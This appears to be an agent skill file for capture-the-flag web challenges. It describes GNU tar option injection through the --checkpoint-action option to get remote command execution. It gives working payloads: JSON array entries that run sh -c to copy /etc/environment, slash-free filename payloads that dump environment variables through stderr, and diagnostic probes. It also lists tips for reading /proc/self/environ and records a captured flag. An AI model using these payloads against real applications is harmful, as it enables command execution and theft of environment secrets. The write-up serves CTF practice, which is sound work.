---
name: ctf-web-tar-option-injection
description: Use when tar checkpoints let injected options run commands.
---
# Tar Option Injection -> RCE (--checkpoint-action)

Proven on: CNCC SnapArchive.

## When
A backup endpoint builds GNU tar from attacker-controlled array entries:
`tar -czf ${archive} -C ${dir} ${files}` — the `files` array is trusted without
validation.

## Get source & secrets first
Create a backup with an ABSOLUTE path in `files` (e.g. `/app/src`) — the API
only type-checks entries, so it archives arbitrary directories, leaking source.
Read the caller to find the exact tar command.

## Inject checkpoint commands
GNU tar option strings passed through the array execute on a checkpoint:
```json
"files": [
  "--checkpoint=1",
  "--checkpoint-action=exec=sh -c 'cat /etc/environment > /tmp/data/uploads/o.txt'"
]
```
Then read the artifact via `/api/files/<out>` (or the uploads listing) to get
the flag/env.

## Variant B — argv injection through uploaded FILE NAMES (FlagYard FsaaS)
When the backup is a shell-built glob over the *uploads directory* itself, e.g.
`tar -czf backup_<type>.tar.gz *.<type>` run in the uploads dir, the injection vector is a
**filename that starts with `-`**. Two structural problems must be solved:

1. **The name must still match the glob** (`*.txt`) *and* pass the upload extension whitelist →
   end the name with `#.txt`: `#` starts a shell comment, so everything after it is ignored by the
   shell while the name still ends in the whitelisted extension.
2. **A filename can never contain `/`** → the payload command must be slash-free. `ls $(env)`
   is ideal: it expands every environment variable into an argument, and each one produces
   `ls: cannot access 'KEY=value': No such file or directory` on **stderr**, which such apps
   typically echo back into the results page. `DYN_FLAG=FlagY{...}` rides out in that error text
   (use `--checkpoint-action=exec=echo $(env) >&2 #.txt` for a whole-env dump as a second read).

Working payload (needs the 10-file default checkpoint interval: payload + 9 filler `.txt` files):

```
--checkpoint-action=exec=ls $(env) #.txt
```

**Diagnostics that prove argv injection before you commit to a payload** — upload
`--checkpoint=1.txt` and read the echoed stderr:
`tar: --checkpoint value is not an integer` means the filename was parsed as an option; a plain
`tar: *.pdf: Cannot stat: No such file or directory` confirms the shell-built glob and that tar's
stderr reaches the client.

Verified live: flag `FlagY{eb37d6ea55c6eda3268a13344a1f341b}` (per-instance), read twice with two
payloads; the leak also revealed `TAR_ARCHIVE`/`TAR_FORMAT=gnu`/`TAR_BLOCKING_FACTOR` and
`_=/usr/local/bin/waitress-serve`.

## When to suspect
- Homepage exposes `/api/files`, `/api/backup`, `/api/info`; `info` leaks paths.
- Backup accepts a filename list that gets shelled into `tar`.
- A backup/discover feature over a user-writable uploads directory whose listing shows
  `tar:` errors (the stderr echo is the exfil channel).

## Pitfall
- Some parsers reject `--checkpoint` as a filename; deliver it as a separate
  array element exactly as tar expects (each option its own string).
- The flag may be in `DYN_FLAG`/env rather than a file — dump `/proc/self/environ`
  or `/etc/environment`.
